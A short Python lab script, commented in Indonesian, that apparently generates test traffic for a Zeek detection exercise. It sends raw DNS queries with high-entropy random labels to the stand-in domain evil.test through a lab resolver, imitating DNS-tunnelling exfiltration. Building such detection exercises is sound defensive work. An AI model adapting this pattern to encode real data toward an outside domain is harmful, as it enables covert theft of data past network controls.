#!/usr/bin/env python3
"""Kartu: DNS smuggling — query DNS dengan label panjang/acak ke evil.test.

Owner: M6. Jalankan dari dalam lab (mis. container `staff`), arahkan resolver
ke DNS lab agar tercatat di dns.log Zeek.
"""
import os
import time

RESOLVER = os.environ.get("DNS_RESOLVER", "172.16.10.53")
DOMAIN = os.environ.get("SMUGGLE_DOMAIN", "evil.test")
COUNT = int(os.environ.get("SMUGGLE_COUNT", "30"))


def query(name, server, timeout=2.0):
    """Kirim query A langsung ke resolver lab.

    socket.gethostbyname() memakai resolver sistem (127.0.0.11 di Docker), jadi
    query tidak pernah sampai ke 172.16.10.53 dan Zeek tidak melihatnya.
    """
    import socket
    import struct

    tid = os.urandom(2)
    header = tid + struct.pack(">HHHHH", 0x0100, 1, 0, 0, 0)
    qname = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".") if p) + b"\x00"
    packet = header + qname + struct.pack(">HH", 1, 1)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        try:
            sock.sendto(packet, (server, 53))
            sock.recvfrom(512)
        except OSError:
            pass  # NXDOMAIN / timeout: yang penting query terkirim


def main():
    for _ in range(COUNT):
        label = os.urandom(30).hex()  # 60 char hex -> entropi tinggi
        query(f"{label}.{DOMAIN}", RESOLVER)
        time.sleep(2)
    print(f"[dns_smuggling] {COUNT} query ke {DOMAIN} via {RESOLVER}")


if __name__ == "__main__":
    main()
